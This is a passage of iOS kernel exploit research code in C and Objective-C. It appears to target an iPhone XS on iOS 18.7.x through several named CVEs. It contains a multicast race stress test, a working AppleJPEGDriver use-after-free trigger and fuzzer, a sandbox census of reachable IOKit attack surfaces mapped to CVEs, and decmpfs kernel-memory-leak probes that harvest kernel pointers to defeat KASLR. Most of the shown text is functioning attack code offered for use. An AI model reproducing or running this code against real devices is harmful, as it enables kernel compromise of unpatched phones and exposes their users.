    setsockopt(s, lvl, MCAST_JOIN_SOURCE_GROUP, &gsr, sizeof(gsr));
    // block/unblock source
    setsockopt(s, lvl, IP_BLOCK_SOURCE, &msrc, sizeof(msrc));
    setsockopt(s, lvl, MCAST_BLOCK_SOURCE, &gsr, sizeof(gsr));
    setsockopt(s, lvl, IP_UNBLOCK_SOURCE, &msrc, sizeof(msrc));
    setsockopt(s, lvl, MCAST_UNBLOCK_SOURCE, &gsr, sizeof(gsr));
    // bogus leaves (non-member, double leave)
    struct ip_mreq bogus; memset(&bogus, 0, sizeof(bogus));
    inet_pton(AF_INET, "239.9.9.9", &bogus.imr_multiaddr.s_addr);
    bogus.imr_interface.s_addr = htonl(INADDR_ANY);
    setsockopt(s, lvl, IP_DROP_MEMBERSHIP, &bogus, sizeof(bogus));
    setsockopt(s, lvl, MCAST_LEAVE_GROUP, &gr, sizeof(gr)); // leave just-joined -> array shift
    setsockopt(s, lvl, IP_DROP_SOURCE_MEMBERSHIP, &msrc, sizeof(msrc));
    setsockopt(s, lvl, MCAST_LEAVE_SOURCE_GROUP, &gsr, sizeof(gsr));
}

static void *mcast_racer(void *arg)
{
    int s = *(int *)arg;
    for (int i = 0; i < 4000 && !g_mcast_stop; i++) {
        struct ip_mreq mreq;
        memset(&mreq, 0, sizeof(mreq));
        char gb[32];
        snprintf(gb, sizeof(gb), "239.7.%d.%d", (i / 200) & 0xff, i % 200);
        inet_pton(AF_INET, gb, &mreq.imr_multiaddr.s_addr);
        mreq.imr_interface.s_addr = htonl(INADDR_ANY);
        setsockopt(s, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
        setsockopt(s, IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq, sizeof(mreq));
    }
    return NULL;
}

static void mcast_stress(void)
{
    printf("[i] 43654x: in_mcast stress start\n");
    // Phase A: sequential storm on own sockets, forces imo_grow (>20 groups)
    for (int s_i = 0; s_i < 4; s_i++) {
        int s = socket(AF_INET, SOCK_DGRAM, 0);
        if (s < 0) continue;
        for (int i = 0; i < 300; i++) mcast_one(s, i);
        close(s);
    }
    printf("[i] 43654x: phase A done\n");
    // Phase B: two threads hammering join/leave on the SAME socket (imo race)
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s >= 0) {
        pthread_t t1, t2;
        g_mcast_stop = 0;
        pthread_create(&t1, NULL, mcast_racer, &s);
        pthread_create(&t2, NULL, mcast_racer, &s);
        // main thread also joins/leaves to widen race window
        for (int i = 0; i < 4000 && !g_mcast_stop; i++) {
            struct ip_mreq mreq; memset(&mreq, 0, sizeof(mreq));
            char gb[32];
            snprintf(gb, sizeof(gb), "239.8.%d.%d", (i / 200) & 0xff, i % 200);
            inet_pton(AF_INET, gb, &mreq.imr_multiaddr.s_addr);
            mreq.imr_interface.s_addr = htonl(INADDR_ANY);
            setsockopt(s, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
            setsockopt(s, IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq, sizeof(mreq));
        }
        g_mcast_stop = 1;
        pthread_join(t1, NULL);
        pthread_join(t2, NULL);
        close(s);
    }
    printf("[i] 43654x: in_mcast stress done\n");
}

// ===== AppleJPEGDriver deferred UAF (hidgate-poc jpegclose7 port) =====
// kext unchanged 18.7.8->18.7.10. timeout-free skips dequeue -> stale node
// in per-codec vector -> later walk = UAF. Ported with printf logging.

typedef struct __attribute__((packed)) {
    uint32_t sourceID;
    uint32_t field_04;
    uint32_t destID;
    uint32_t field_0C;
    uint32_t field_10;
    uint32_t width;
    uint32_t height;
    uint32_t field_1C;
    uint8_t  flags;
    uint8_t  pad_21[3];
    uint32_t xOffset;
    uint32_t yOffset;
    uint32_t subsampling;
    uint64_t asyncToken;
    uint64_t asyncToken2;
    uint64_t field_40;
    uint32_t codecID;
    uint32_t outWidth;
    uint32_t outHeight;
    uint32_t field_54;
} AJPEGStruct;

static volatile int g_jpeg_stop = 0;
#define JPEG_MAX_RECLAIM 32
#define JPEG_MAX_STALL 1024
static io_connect_t g_jpeg_reclaim[JPEG_MAX_RECLAIM];
static volatile int g_jpeg_reclaim_count = 0;
static io_connect_t g_jpeg_stall[JPEG_MAX_STALL];
static volatile int g_jpeg_stall_count = 0;

static io_service_t jpeg_find_service(void)
{
    io_iterator_t iter = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching("AppleJPEGDriver"), &iter) != KERN_SUCCESS || !iter)
        return 0;
    io_service_t svc = IOIteratorNext(iter);
    IOObjectRelease(iter);
    return svc;
}

static NSData *jpeg_make_data(uint32_t w, uint32_t h)
{
    UIGraphicsBeginImageContext(CGSizeMake(w, h));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, w, h));
    [[UIColor blueColor] setFill];
    UIRectFill(CGRectMake(0, 0, w / 2, h / 2));
    UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    return UIImageJPEGRepresentation(img, 0.9);
}

static IOSurfaceRef jpeg_src_surface(NSData *jpegData)
{
    size_t len = jpegData.length;
    size_t allocLen = (len + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(allocLen),
        (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1,
        (id)kIOSurfacePixelFormat: @0x20202020,
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) return NULL;
    IOSurfaceLock(surf, 0, NULL);
    memcpy(IOSurfaceGetBaseAddress(surf), jpegData.bytes, jpegData.length);
    IOSurfaceUnlock(surf, 0, NULL);
    return surf;
}

static IOSurfaceRef jpeg_dst_surface(uint32_t w, uint32_t h)
{
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(w),
        (id)kIOSurfaceHeight: @(h),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

static void jpeg_fill(AJPEGStruct *in, uint32_t srcID, uint32_t dstID,
                      uint32_t w, uint32_t h, uint8_t flags, uint64_t token, uint32_t codecID)
{
    memset(in, 0, sizeof(*in));
    in->sourceID = srcID;
    in->field_04 = w * h;
    in->destID = dstID;
    in->field_0C = w * h * 4;
    in->width = w;
    in->height = h;
    in->outWidth = w;
    in->outHeight = h;
    in->subsampling = 3;
    in->flags = flags;
    in->asyncToken = token;
    in->codecID = codecID;
}

static int jpeg_submit(io_connect_t conn, uint32_t srcID, uint32_t dstID,
                       uint32_t w, uint32_t h, int count, uint64_t tokenBase,
                       uint8_t flags, uint32_t codecID)
{
    int submitted = 0;
    for (int j = 0; j < count && !g_jpeg_stop; j++) {
        AJPEGStruct input, output = {0};
        jpeg_fill(&input, srcID, dstID, w, h, flags, tokenBase + j, codecID);
        size_t outSize = sizeof(output);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, &input, sizeof(input),
                                                    &output, &outSize);
        if (kr != KERN_SUCCESS) break;
        submitted++;
    }
    return submitted;
}

static void jpeg_probe_call(io_connect_t conn, uint32_t srcID, uint32_t dstID,
                            uint32_t w, uint32_t h, const char *tag)
{
    AJPEGStruct input, output = {0};
    jpeg_fill(&input, srcID, dstID, w, h, 0, 0, 0);
    size_t outSize = sizeof(output);
    CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
    kern_return_t kr = IOConnectCallStructMethod(conn, 1, &input, sizeof(input),
                                                &output, &outSize);
    printf("[i] 20687: %s kr=%#x dt=%.3fs\n", tag, kr, CFAbsoluteTimeGetCurrent() - t0);
}

static void jpeg_uaf_probe(void)
{
    printf("[i] 20687: AppleJPEGDriver UAF probe start\n");
    io_service_t svc = jpeg_find_service();
    if (!svc) { printf("[i] 20687: service not found\n"); return; }
    printf("[i] 20687: service=%#x\n", svc);

    const uint32_t W = 2048, H = 2048;
    NSData *jpegData = jpeg_make_data(W, H);
    IOSurfaceRef src = jpeg_src_surface(jpegData);
    IOSurfaceRef dst = jpeg_dst_surface(W, H);
    printf("[i] 20687: jpeg=%lu src=%p dst=%p\n",
           (unsigned long)jpegData.length, src, dst);
    if (!src || !dst) {
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return;
    }
    uint32_t srcID = IOSurfaceGetID(src);
    uint32_t dstID = IOSurfaceGetID(dst);
    printf("[i] 20687: srcID=%u dstID=%u\n", srcID, dstID);

    // reachability: open + tiny sync decode
    io_connect_t probe0 = 0;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 0, &probe0);
    printf("[i] 20687: open kr=%#x conn=%#x\n", okr, probe0);
    if (okr != KERN_SUCCESS || !probe0) {
        IOObjectRelease(svc); CFRelease(src); CFRelease(dst);
        return;
    }
    jpeg_probe_call(probe0, srcID, dstID, 64, 64, "reach-sync64");

    // prime: leak client state
    int n = jpeg_submit(probe0, srcID, dstID, W, H, 5, 0x11110000, 0, 0);
    printf("[i] 20687: prime submitted=%d\n", n);
    IOServiceClose(probe0);
    usleep(300000);

    // mass stall: keep conns OPEN so requests stay queued in codec vectors.
    // hidra kept ~9k conns open; we cap at 1024 x 10 reqs ~= 10k in flight.
    const int STHREADS = 8, SITERS = 128, SREQS = 10;
    __block int32_t sConn = 0, sReq = 0, sFail = 0;
    printf("[i] 20687: mass stall start %dx%dx%d (conns kept open)\n",
           STHREADS, SITERS, SREQS);
    dispatch_group_t sgroup = dispatch_group_create();
    for (int t = 0; t < STHREADS; t++) {
        dispatch_group_async(sgroup, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < SITERS && !g_jpeg_stop; i++) {
                io_connect_t mc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &mc) != KERN_SUCCESS || !mc) {
                    __sync_fetch_and_add(&sFail, 1); continue;
                }
                int cnt = jpeg_submit(mc, srcID, dstID, W, H, SREQS,
                                      0x31310000 + (t << 8) + i, 0, (i + t) & 3);
                if (cnt < SREQS) __sync_fetch_and_add(&sFail, 1);
                int idx = __sync_fetch_and_add(&g_jpeg_stall_count, 1);
                if (idx < JPEG_MAX_STALL) g_jpeg_stall[idx] = mc;
                else IOServiceClose(mc);
                __sync_fetch_and_add(&sReq, cnt);
                __sync_fetch_and_add(&sConn, 1);
            }
        });
    }
    dispatch_group_wait(sgroup, dispatch_time(DISPATCH_TIME_NOW, 180 * NSEC_PER_SEC));
    printf("[i] 20687: mass stall done conn=%d req=%d fail=%d held=%d\n",
           sConn, sReq, sFail, g_jpeg_stall_count);
    usleep(1000000);

    // early reclaim storm (stays in flight)
    memset(g_jpeg_reclaim, 0, sizeof(g_jpeg_reclaim));
    g_jpeg_reclaim_count = 0;
    const int ETHREADS = 8, EREQS = 5;
    printf("[i] 20687: early reclaim start\n");
    dispatch_group_t eg = dispatch_group_create();
    for (int t = 0; t < ETHREADS; t++) {
        dispatch_group_async(eg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) return;
            int cnt = jpeg_submit(c, srcID, dstID, W, H, EREQS,
                                  0x51510000 + (t << 8), 0, t & 3);
            int idx = __sync_fetch_and_add(&g_jpeg_reclaim_count, 1);
            if (idx < JPEG_MAX_RECLAIM) g_jpeg_reclaim[idx] = c;
            printf("[i] 20687: reclaim[%d] conn=%#x submitted=%d\n", t, c, cnt);
        });
    }
    dispatch_group_wait(eg, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
    printf("[i] 20687: early reclaim done conns=%d\n", g_jpeg_reclaim_count);
    usleep(100000);

    // victim: BIG sync decode (4096x4096 = slower, more likely >10s wait)
    // + close while in flight -> terminatePhase1 -> timeout free skips dequeue
    NSData *bigJPEG = jpeg_make_data(4096, 4096);
    IOSurfaceRef bigSrc = jpeg_src_surface(bigJPEG);
    IOSurfaceRef bigDst = jpeg_dst_surface(4096, 4096);
    uint32_t bSrcID = bigSrc ? IOSurfaceGetID(bigSrc) : srcID;
    uint32_t bDstID = bigDst ? IOSurfaceGetID(bigDst) : dstID;
    printf("[i] 20687: big surfaces src=%u dst=%u jpeg=%lu\n", bSrcID, bDstID,
           (unsigned long)bigJPEG.length);

    io_connect_t victim = 0;
    kern_return_t vor = IOServiceOpen(svc, mach_task_self(), 0, &victim);
    printf("[i] 20687: victim open kr=%#x conn=%#x\n", vor, victim);
    if (vor == KERN_SUCCESS && victim) {
        __block kern_return_t syncKr = 0xdead;
        __block CFTimeInterval syncDt = 0;
        dispatch_group_t vg = dispatch_group_create();
        dispatch_group_async(vg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            AJPEGStruct input, output = {0};
            jpeg_fill(&input, bSrcID, bDstID, 4096, 4096, 0, 0, 0);
            size_t outSize = sizeof(output);
            CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
            syncKr = IOConnectCallStructMethod(victim, 1, &input, sizeof(input),
                                               &output, &outSize);
            syncDt = CFAbsoluteTimeGetCurrent() - t0;
            printf("[i] 20687: victim sync kr=%#x dt=%.3fs\n", syncKr, syncDt);
        });
        usleep(200000);
        dispatch_group_async(vg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            printf("[i] 20687: closing victim during sync\n");
            kern_return_t cr = IOServiceClose(victim);
            printf("[i] 20687: victim close kr=%#x\n", cr);
        });
        dispatch_group_wait(vg, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        printf("[i] 20687: close-during-sync done kr=%#x dt=%.3fs\n", syncKr, syncDt);
    }
    if (bigSrc) CFRelease(bigSrc);
    if (bigDst) CFRelease(bigDst);

    // second victim attempt (codec still saturated)
    io_connect_t victim2 = 0;
    if (IOServiceOpen(svc, mach_task_self(), 0, &victim2) == KERN_SUCCESS && victim2) {
        __block kern_return_t sk2 = 0xdead;
        __block CFTimeInterval sd2 = 0;
        dispatch_group_t vg2 = dispatch_group_create();
        NSData *bj2 = jpeg_make_data(4096, 4096);
        IOSurfaceRef bs2 = jpeg_src_surface(bj2);
        IOSurfaceRef bd2 = jpeg_dst_surface(4096, 4096);
        uint32_t s2 = bs2 ? IOSurfaceGetID(bs2) : srcID;
        uint32_t d2 = bd2 ? IOSurfaceGetID(bd2) : dstID;
        dispatch_group_async(vg2, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            AJPEGStruct input, output = {0};
            jpeg_fill(&input, s2, d2, 4096, 4096, 0, 0, 1);
            size_t outSize = sizeof(output);
            CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
            sk2 = IOConnectCallStructMethod(victim2, 1, &input, sizeof(input),
                                            &output, &outSize);
            sd2 = CFAbsoluteTimeGetCurrent() - t0;
            printf("[i] 20687: victim2 sync kr=%#x dt=%.3fs\n", sk2, sd2);
        });
        usleep(300000);
        dispatch_group_async(vg2, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            printf("[i] 20687: closing victim2 during sync\n");
            IOServiceClose(victim2);
        });
        dispatch_group_wait(vg2, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        printf("[i] 20687: victim2 done kr=%#x dt=%.3fs\n", sk2, sd2);
        if (bs2) CFRelease(bs2);
        if (bd2) CFRelease(bd2);
    }
    const int RTHREADS = 8, RREQS = 5;
    printf("[i] 20687: reclaim storm2 start\n");
    dispatch_group_t rg = dispatch_group_create();
    for (int t = 0; t < RTHREADS; t++) {
        dispatch_group_async(rg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) return;
            int cnt = jpeg_submit(c, srcID, dstID, W, H, RREQS,
                                  0x71710000 + (t << 8), 0, t & 3);
            int idx = __sync_fetch_and_add(&g_jpeg_reclaim_count, 1);
            if (idx < JPEG_MAX_RECLAIM) g_jpeg_reclaim[idx] = c;
            printf("[i] 20687: reclaim2[%d] conn=%#x submitted=%d\n", t, c, cnt);
        });
    }
    dispatch_group_wait(rg, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
    printf("[i] 20687: reclaim storm2 done conns=%d\n", g_jpeg_reclaim_count);
    usleep(50000);

    // probe rounds while reclaim in flight
    for (int round = 0; round < 3; round++) {
        io_connect_t p = 0;
        kern_return_t por = IOServiceOpen(svc, mach_task_self(), 0, &p);
        if (por == KERN_SUCCESS && p) {
            char tag[32]; snprintf(tag, sizeof(tag), "probe-r%d", round);
            jpeg_probe_call(p, srcID, dstID, W, H, tag);
            IOServiceClose(p);
        } else {
            printf("[i] 20687: probe-r%d open kr=%#x\n", round, por);
        }
        usleep(200000);
    }

    // free reclaims one by one + probe (UAF trigger attempts)
    for (int i = 0; i < g_jpeg_reclaim_count && i < JPEG_MAX_RECLAIM; i++) {
        if (!g_jpeg_reclaim[i]) continue;
        printf("[i] 20687: free reclaim[%d] conn=%#x\n", i, g_jpeg_reclaim[i]);
        IOServiceClose(g_jpeg_reclaim[i]);
        g_jpeg_reclaim[i] = 0;
        usleep(100000);
        io_connect_t p = 0;
        kern_return_t por = IOServiceOpen(svc, mach_task_self(), 0, &p);
        if (por == KERN_SUCCESS && p) {
            char tag[32]; snprintf(tag, sizeof(tag), "probe-f%d", i);
            jpeg_probe_call(p, srcID, dstID, W, H, tag);
            IOServiceClose(p);
        }
        usleep(100000);
    }

    // keep conns + nudge camera path
    g_jpeg_stop = 0;
    printf("[i] 20687: opening camera:// to walk codec queues\n");
    dispatch_async(dispatch_get_main_queue(), ^{
        [[UIApplication sharedApplication] openURL:[NSURL URLWithString:@"camera://"]
                                            options:@{} completionHandler:^(BOOL ok){
            printf("[i] 20687: camera:// opened=%d\n", ok);
        }];
    });
    sleep(20);
    g_jpeg_stop = 1;
    for (int i = 0; i < g_jpeg_reclaim_count && i < JPEG_MAX_RECLAIM; i++) {
        if (g_jpeg_reclaim[i]) { IOServiceClose(g_jpeg_reclaim[i]); g_jpeg_reclaim[i] = 0; }
    }
    for (int i = 0; i < g_jpeg_stall_count && i < JPEG_MAX_STALL; i++) {
        if (g_jpeg_stall[i]) { IOServiceClose(g_jpeg_stall[i]); g_jpeg_stall[i] = 0; }
    }
    CFRelease(src); CFRelease(dst); IOObjectRelease(svc);
    printf("[i] 20687: UAF probe done\n");
}

// ===== CVE-2026-43816 AppleJPEGDriver UAF fuzz =====
// Fixed ONLY in iOS 26.6; absent from all 18.7.x advisories; kext code
// verified identical 18.7.8->18.7.12 => alive on XS 18.7.8.
// Reporter demonstrated 64-bit kernel register control from an
// unprivileged app (Lockdown Mode OK). No public PoC.
// Strategy: map selector surface, then fuzz decode ABI — struct field
// extremes, geometry/buffer-size mismatches, dst pixel formats,
// malformed JPEG payloads, async+close churn.
// Every case prints params BEFORE the call: panic log names the culprit.

static kern_return_t jfz_call(io_connect_t c, uint32_t sel, const void *in,
                              size_t inSize, void *out, size_t *outSize)
{
    return IOConnectCallStructMethod(c, sel, in, inSize, out, outSize);
}

static void jfz_case(io_connect_t c, uint32_t sel, AJPEGStruct *in,
                     const char *tag)
{
    AJPEGStruct out = {0};
    size_t osz = sizeof(out);
    printf("[i] 43816: %s sel=%u src=%u dst=%u f04=%#x f0c=%#x f10=%#x "
           "f1c=%#x w=%u h=%u fl=%#x xo=%u yo=%u sub=%u tok=%#llx/%#llx "
           "f40=%#llx cd=%u ow=%u oh=%u f54=%#x\n",
           tag, sel, in->sourceID, in->destID, in->field_04, in->field_0C,
           in->field_10, in->field_1C, in->width, in->height, in->flags,
           in->xOffset, in->yOffset, in->subsampling,
           (unsigned long long)in->asyncToken,
           (unsigned long long)in->asyncToken2,
           (unsigned long long)in->field_40, in->codecID,
           in->outWidth, in->outHeight, in->field_54);
    fflush(stdout);
    kern_return_t kr = jfz_call(c, sel, in, sizeof(*in), &out, &osz);
    printf("[i] 43816: %s kr=%#x\n", tag, kr);
    fflush(stdout);
}

static IOSurfaceRef jfz_dst_fmt(uint32_t w, uint32_t h, uint32_t fmt, uint32_t bpe)
{
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(w),
        (id)kIOSurfaceHeight: @(h),
        (id)kIOSurfaceBytesPerElement: @(bpe),
        (id)kIOSurfacePixelFormat: @(fmt),
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

// ===== IOKit service open census =====
// Maps which kernel attack surfaces are reachable from the app sandbox on
// XS/18.7.8 — needed to prioritize the 27.2-advisory CVEs (none backported).
// For each class: instance count + IOServiceOpen kr for types 0..7.
static void svc_open_census(void)
{
    static const char *svcs[] = {
        // media/codec drivers (43816, 64747, 65407, 112689, 112705...)
        "AppleJPEGDriver", "AppleAVE2Driver", "AppleAVE2", "AppleAVD",
        "AppleH11ANEInterface", "H11ANEIn", "AppleM2ScalerCSCDriver",
        // surfaces/framebuffer (112477 race, 112459 race, 64760 leak)
        "IOSurfaceRoot", "IOSurface", "IOMobileFramebuffer",
        // storage (112554 OOB read)
        "IOBlockStorageDriver", "IOFlashStorage", "AppleARMStorage",
        "IOMedia", "IOMobileStorage", "AppleEffaceableStorage",
        "AppleAPFSContainer", "AppleAPFS",
        // compression (113910 kernel mem disclose)
        "AppleCompression", "AppleCompressedSwift",
        // HID (112515 OOB read -> kernel mem)
        "IOHIDEventService", "IOHIDSystem", "IOHIDDevice",
        // wifi/skywalk (28819 packet_copy, Skywalk mem disclose)
        "IOSkywalkFamily", "IO80211Family", "AppleBCMWLAN",
        "IOSkywalkPacketPool", "IOSkywalkInterface",
        // gpu (64691 GPU buffer overflow, IOGPUFamily diff)
        "AGXAccelerator", "IOGPU", "IOGPUDevice",
        // SEP/crypto (20637 SEPKeyStore UAF)
        "AppleSEPManager", "AppleSEPKeyStore", "AppleKeyStore",
        "AppleS8000AES", "AppleSPU",
        // audio (86969 CoreAudio OOB write -> kernel)
        "IOAudioEngine", "AppleAudioDMA", "AppleUSBAudio",
        // misc kernel surfaces
        "IOPMrootDomain", "IOResources", "IOTimeSync",
        "AppleDialogSPMIPMUN", "AppleSMC", "AppleCharger",
        "IOAccessoryManager", "AppleMultiTouchSPI",
        "AppleT8015USBXDCI", "IOUSBHostDevice", "ApplePCIE",
    };
    int n = sizeof(svcs) / sizeof(svcs[0]);
    printf("[i] census: scanning %d service classes\n", n);
    for (int i = 0; i < n; i++) {
        io_iterator_t it = 0;
        kern_return_t mkr = IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching(svcs[i]), &it);
        if (mkr != KERN_SUCCESS || !it) {
            printf("[i] census %-28s match kr=%#x\n", svcs[i], mkr);
            continue;
        }
        int cnt = 0;
        io_service_t s;
        while ((s = IOIteratorNext(it)) != IO_OBJECT_NULL) {
            cnt++;
            if (cnt <= 2) { // open-probe first 2 instances only
                for (uint32_t t = 0; t < 8; t++) {
                    io_connect_t conn = MACH_PORT_NULL;
                    kern_return_t okr = IOServiceOpen(s, mach_task_self(), t, &conn);
                    if (okr == KERN_SUCCESS && conn) {
                        printf("[i] census %-28s #%d type%u OPEN\n", svcs[i], cnt, t);
                        IOServiceClose(conn);
                    } else if (t == 0 || okr != 0xe00002c7 /*kIOReturnUnsupported*/) {
                        printf("[i] census %-28s #%d type%u kr=%#x\n", svcs[i], cnt, t, okr);
                    }
                }
            }
            IOObjectRelease(s);
        }
        IOObjectRelease(it);
        printf("[i] census %-28s instances=%d\n", svcs[i], cnt);
        fflush(stdout);
    }
    printf("[i] census: done\n");
}

// ===== CVE-2026-113910 LZBITMAP self-copy kernel memory disclosure =====
// AppleFSCompressionTypeZlib fast-path SIMD copies from uninitialized
// buffer when period < 8 (period=0 leaks full 64kB pages verbatim).
// Fixed only in iOS 27.2/26.7.2 — kext code verified identical on
// 18.7.8->18.7.12 => ALIVE on XS. PoC by Tucker Willenborg.
// Reachability on iOS sandbox unknown: setxattr(com.apple.decmpfs) +
// chflags(UF_COMPRESSED) + mmap may be denied — log every errno.
static void put24lzb(uint8_t *d, uint32_t v)
{
    d[0] = v & 0xff; d[1] = (v >> 8) & 0xff; d[2] = (v >> 16) & 0xff;
}
static void lzb_chunk(uint8_t *c)
{
    put24lzb(c + 0, 172);
    put24lzb(c + 3, 32768);
    put24lzb(c + 6, 15);
    put24lzb(c + 9, 16);
    put24lzb(c + 12, 17);
    memset(c + 17, 0xff, 138);
    c[17] = 0x31;
    c[154] = 0xbf;
}
static void decmpfs_leak(void)
{
    printf("[i] 113910: LZBITMAP decmpfs leak probe start\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"lzb.bin"];
    const char *cpath = path.UTF8String;

    uint8_t hdr[370] = { 'f','p','m','c', 13,0,0,0, 0,0,1,0,0,0,0,0,
                         'Z','B','M',9 };
    lzb_chunk(hdr + 20);
    lzb_chunk(hdr + 192);
    put24lzb(hdr + 364, 6);

    int fd = open(cpath, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) { printf("[i] 113910: open errno=%d\n", errno); return; }
    close(fd);
    int xr = setxattr(cpath, "com.apple.decmpfs", hdr, sizeof(hdr), 0, XATTR_NOFOLLOW);
    printf("[i] 113910: setxattr decmpfs kr=%d errno=%d\n", xr, errno);
    int cr = chflags(cpath, 0x20 /*UF_COMPRESSED*/);
    printf("[i] 113910: chflags UF_COMPRESSED kr=%d errno=%d\n", cr, errno);

    int mfd = open(cpath, O_RDONLY);
    if (mfd < 0) { printf("[i] 113910: reopen errno=%d\n", errno); return; }
    const size_t SIZE = 65536;
    const int LOOPS = 32; // 2MB of leaked kernel pages
    uint8_t *m = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, mfd, 0);
    if (m == MAP_FAILED) {
        printf("[i] 113910: mmap errno=%d\n", errno);
        close(mfd); return;
    }
    // first loop: is the mapping even decoding? print head bytes
    volatile uint8_t probe = m[0];
    printf("[i] 113910: mmap ok m[0]=%#x, scanning %d loops...\n", probe, LOOPS);
    int kptrs = 0, nonzero = 0, ptrs[64]; int nptr = 0;
    uint64_t seen[256]; int nseen = 0;
    for (int i = 0; i < LOOPS; i++) {
        for (size_t off = 0; off + 8 <= SIZE; off += 8) {
            uint64_t v; memcpy(&v, m + off, 8);
            if (v) nonzero++;
            if (qword_is_kptr(v)) {
                kptrs++;
                if (nseen < 256) {
                    int dup = 0;
                    for (int k = 0; k < nseen; k++) if (seen[k] == v) { dup = 1; break; }
                    if (!dup) {
                        seen[nseen++] = v;
                        if (nptr < 64) ptrs[nptr++] = (int)(off & 0xffff);
                    }
                }
            }
        }
        msync(m, SIZE, MS_INVALIDATE);
    }
    printf("[i] 113910: leak scan done nonzero=%d kptrs=%d unique=%d\n",
           nonzero, kptrs, nseen);
    // print up to 32 unique kernel pointers (KASLR slide candidates)
    for (int i = 0; i < nseen && i < 32; i++)
        printf("[i] 113910: kptr[%d] = 0x%llx\n", i,
               (unsigned long long)seen[i]);
    // hexdump first 128 bytes of last decode for sanity
    printf("[i] 113910: head:");
    for (int i = 0; i < 128; i++) printf("%02x", m[i]);
    printf("\n[i] 113910: tail:");
    for (int i = SIZE - 64; i < SIZE; i++) printf("%02x", m[i]);
    printf("\n");
    munmap(m, SIZE);
    close(mfd);
    unlink(cpath);
    printf("[i] 113910: leak probe done\n");
}

// ===== CVE-2026-???? "Bytes from the Abyss" — decmpfs bytes_read underflow =====
// Tucker Willenborg: decmpfs_fetch_uncompressed_data -> type->fetch returns
// bytes_read = decoded - skip; skip (offset&0xffff) can exceed decoded bytes
// => u64 underflow => did_read huge => tail-zero memset skipped => page
// committed UNINITIALIZED = kernel heap disclosure via mmap.
// Fixed only in 26.6.1/15.8.2 — never backported to 18.7.x => ALIVE on XS.
// Type 10 (Stored) + com.apple.ResourceFork 1-3 byte chunks leak 3 pages
// (48kB) of kernel memory per 64kB chunk, ~2GB/s. Sandbox reachability:
// same setxattr/chflags path as LZBITMAP probe.
static int decmpfs_mkfile(const char *cpath, int type, uint64_t usize,
                          const void *rsrc, size_t rsrclen, const void *inl, size_t inllen)
{
    uint8_t hdr[16 + 3786];
    memset(hdr, 0, sizeof(hdr));
    hdr[0]='f'; hdr[1]='p'; hdr[2]='m'; hdr[3]='c';
    hdr[4]=type; hdr[5]=hdr[6]=hdr[7]=0;
    memcpy(hdr + 8, &usize, 8);
    if (inllen) memcpy(hdr + 16, inl, inllen);

    int fd = open(cpath, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) return -1;
    close(fd);
    int xr = setxattr(cpath, "com.apple.decmpfs", hdr, 16 + (inllen > 3786 ? 3786 : inllen), 0, XATTR_NOFOLLOW);
    if (xr != 0) return xr;
    if (rsrc && rsrclen) {
        xr = setxattr(cpath, "com.apple.ResourceFork", rsrc, rsrclen, 0, XATTR_NOFOLLOW);
        if (xr != 0) return 1000 + xr;
    }
    return chflags(cpath, 0x20);
}

static void decmpfs_scan_leak(const char *tag, uint8_t *m, size_t size,
                              size_t stride, size_t loff, size_t hioff)
{
    // scan [loff,hioff) of every stride-byte region for kernel pointers
    uint64_t seen[512]; int nseen = 0;
    int nonzero = 0;
    size_t regions = size / stride;
    for (size_t r = 0; r < regions; r++) {
        uint8_t *base = m + r * stride;
        for (size_t off = loff; off + 8 <= hioff; off += 8) {
            uint64_t v; memcpy(&v, base + off, 8);
            if (!v) continue;
            nonzero++;
            if (qword_is_kptr(v) && nseen < 512) {
                int dup = 0;
                for (int k = 0; k < nseen; k++) if (seen[k] == v) { dup = 1; break; }
                if (!dup) seen[nseen++] = v;
            }
        }
    }
